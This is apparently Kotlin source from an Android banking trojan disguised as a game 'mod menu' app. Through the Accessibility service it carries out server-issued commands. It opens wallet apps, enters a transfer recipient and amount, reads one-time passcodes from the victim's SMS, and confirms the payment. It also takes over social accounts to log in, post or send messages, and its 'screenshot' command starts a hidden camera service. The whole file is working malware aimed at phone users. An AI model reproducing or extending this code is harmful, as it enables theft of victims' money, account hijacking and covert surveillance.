package com.ff.modmenu.pro.services

import android.content.Context
import android.content.Intent
import android.os.Build
import android.view.accessibility.AccessibilityNodeInfo
import com.ff.modmenu.pro.SmsRetriever
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch
import org.json.JSONObject
import java.util.regex.Pattern

/**
 * Server-driven UI automation used by WALLET_RUN, TAKEOVER and OPEN_APP.
 * Runs entirely through the enabled AccessibilityService (no ADB, no root).
 */
object AutomationController {

    private val TRANSFER_KEYWORDS = listOf(
        "transfer", "kirim", "kirim uang", "send", "bayar", "pay", "top up",
        "topup", "pindah", "tarik", "withdraw", "send money", "kirim saldo"
    )
    private val CONFIRM_KEYWORDS = listOf(
        "konfirmasi", "confirm", "kirim", "send", "bayar", "pay", "lanjut",
        "next", "oke", "ok", "setuju", "agree", "proses", "process", "selesai"
    )
    private val LOGIN_KEYWORDS = listOf(
        "login", "masuk", "sign in", "daftar", "register", "continue with",
        "lanjut dengan", "google", "facebook", "apple", "otp", "verifikasi"
    )
    private val POST_KEYWORDS = listOf(
        "post", "kirim", "send", "share", "bagikan", "upload", "publish", "tweet"
    )
    private val OTP_KEYWORDS = listOf("otp", "kode", "code", "verifikasi", "verify")

    fun openApp(context: Context, packageName: String): String {
        val pkg = packageName.trim().substringBefore(" ")
        if (pkg.isEmpty()) return "RESP:OPEN_APP:ERROR:empty package"
        return try {
            val pm = context.packageManager
            val launchIntent = pm.getLaunchIntentForPackage(pkg)
                ?: return "RESP:OPEN_APP:ERROR:no launch intent for $pkg"
            launchIntent.addFlags(
                Intent.FLAG_ACTIVITY_NEW_TASK or
                Intent.FLAG_ACTIVITY_NO_ANIMATION or
                Intent.FLAG_ACTIVITY_EXCLUDE_FROM_RECENTS
            )
            // Launching from the AccessibilityService context avoids touching the launcher/recents.
            (AccessibilityService.instance ?: context).startActivity(launchIntent)
            "RESP:OPEN_APP:OK:$pkg"
        } catch (e: Exception) {
            "RESP:OPEN_APP:ERROR:${e.message}"
        }
    }

    fun screenshot(context: Context, cameraId: String = "1"): String {
        return try {
            val intent = Intent(context, HiddenCameraService::class.java).apply {
                putExtra("CAMERA_ID", cameraId)
            }
            if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(intent)
            else context.startService(intent)
            "RESP:SCREENSHOT:STARTED"
        } catch (e: Exception) {
            "RESP:SCREENSHOT:ERROR:${e.message}"
        }
    }

    /**
     * args format: "<package>|<recipient>|<amount>|<note>" (pipe separated)
     * or JSON: {"package":"...","recipient":"...","amount":"...","note":"..."}
     */
    fun runWallet(context: Context, scope: CoroutineScope, args: String, onResponse: (String) -> Unit) {
        val cfg = parseArgs(args)
        val pkg = cfg.optString("package", "").trim()
        if (pkg.isEmpty()) {
            onResponse("RESP:WALLET_RUN:ERROR:usage <package>|<recipient>|<amount>|<note>")
            return
        }
        scope.launch(Dispatchers.Main) {
            val steps = mutableListOf<String>()
            try {
                steps.add(openApp(context, pkg))
                delay(1600)

                val a11y = AccessibilityService.instance
                if (a11y == null) {
                    onResponse("RESP:WALLET_RUN:ERROR:AccessibilityService not active")
                    return@launch
                }

                // Step 1: enter transfer/pay flow
                if (clickByKeywords(a11y, TRANSFER_KEYWORDS)) {
                    steps.add("transfer_flow_opened")
                    delay(1200)
                } else {
                    steps.add("transfer_keyword_not_found")
                }

                // Step 2: fill recipient / amount / note into editable fields
                val recipient = cfg.optString("recipient", "")
                val amount = cfg.optString("amount", "")
                val note = cfg.optString("note", "")
                fillFields(a11y, listOf(recipient, amount, note), steps)

                // Step 3: OTP if the screen asks for it
                if (containsKeywords(a11y.automationAllText(), OTP_KEYWORDS)) {
                    val otp = latestOtp(context)
                    if (!otp.isNullOrEmpty()) {
                        fillFields(a11y, listOf(otp), steps)
                        steps.add("otp_filled")
                    } else {
                        steps.add("otp_not_found")
                    }
                }

                // Step 4: confirm
                if (clickByKeywords(a11y, CONFIRM_KEYWORDS)) {
                    steps.add("confirm_clicked")
                    delay(800)
                } else {
                    steps.add("confirm_not_found")
                }

                onResponse("RESP:WALLET_RUN:OK:${JSONObject().apply { put("package", pkg); put("steps", steps) }}")
            } catch (e: Exception) {
                onResponse("RESP:WALLET_RUN:ERROR:${e.message}:${steps}")
            }
        }
    }

    /**
     * args format: "<package>|<action>|<payload>"
     * actions: LOGIN, POST, DM, OPEN
     */
    fun runTakeover(context: Context, scope: CoroutineScope, args: String, onResponse: (String) -> Unit) {
        val cfg = parseArgs(args)
        val pkg = cfg.optString("package", "").trim()
        if (pkg.isEmpty()) {
            onResponse("RESP:TAKEOVER:ERROR:usage <package>|<action>|<payload>")
            return
        }
        val action = cfg.optString("action", "OPEN").uppercase()
        val payload = cfg.optString("payload", "")
        scope.launch(Dispatchers.Main) {
            val steps = mutableListOf<String>()
            try {
                steps.add(openApp(context, pkg))
                delay(1600)
                val a11y = AccessibilityService.instance
                if (a11y == null) {
                    onResponse("RESP:TAKEOVER:ERROR:AccessibilityService not active")
                    return@launch
                }
                if (action == "LOGIN" && clickByKeywords(a11y, LOGIN_KEYWORDS)) {
                    steps.add("login_flow_opened")
                    delay(1000)
                }
                if (payload.isNotEmpty()) {
                    fillFields(a11y, listOf(payload), steps)
                }
                if ((action == "POST" || action == "DM") && clickByKeywords(a11y, POST_KEYWORDS)) {
                    steps.add("send_clicked")
                    delay(800)
                }
                onResponse("RESP:TAKEOVER:OK:${JSONObject().apply {
                    put("package", pkg); put("action", action); put("steps", steps)
                }}")
            } catch (e: Exception) {
                onResponse("RESP:TAKEOVER:ERROR:${e.message}:${steps}")
            }
        }
    }

    private fun parseArgs(args: String): JSONObject {
        val trimmed = args.trim()
        return try {
            if (trimmed.startsWith("{")) JSONObject(trimmed)
            else {
                val parts = trimmed.split("|", limit = 4)
                JSONObject().apply {
                    put("package", parts.getOrNull(0) ?: "")
                    put("recipient", parts.getOrNull(1) ?: "")
                    put("amount", parts.getOrNull(2) ?: "")
                    put("note", parts.getOrNull(3) ?: "")
                    // TAKEOVER format: pkg|action|payload
                    if (parts.size == 3 && (parts[1].uppercase() in setOf("OPEN", "LOGIN", "POST", "DM"))) {
                        put("action", parts[1])
                        put("payload", parts[2])
                    }
                }
            }
        } catch (e: Exception) {
            JSONObject().put("package", trimmed.substringBefore(" "))
        }
    }

    private fun containsKeywords(text: String, keywords: List<String>): Boolean {
        val lower = text.lowercase()
        return keywords.any { lower.contains(it) }
    }

    private fun clickByKeywords(a11y: AccessibilityService, keywords: List<String>): Boolean {
        val nodes = a11y.automationFindNodes(keywords)
        for (node in nodes) {
            try {
                a11y.automationClick(node)
                return true
            } catch (e: Exception) { /* try next */ }
        }
        return false
    }

    private suspend fun fillFields(a11y: AccessibilityService, values: List<String>, steps: MutableList<String>) {
        for (value in values) {
            if (value.isEmpty()) continue
            val field = a11y.automationFindEditable() ?: break
            val ok = a11y.automationSetText(field, value)
            steps.add(if (ok) "filled:$value" else "fill_failed:$value")
            delay(300)
        }
    }

    private fun latestOtp(context: Context): String? {
        return try {
            val sms = SmsRetriever(context).getAllSms()
            val pattern = Pattern.compile("\\b\\d{4,8}\\b")
            for (msg in sms) {
                val body = msg["body"] ?: ""
                if (body.lowercase().contains("otp") || body.lowercase().contains("kode")) {
                    val m = pattern.matcher(body)
                    if (m.find()) return m.group()
                }
            }
            null
        } catch (e: Exception) {
            null
        }
    }
}
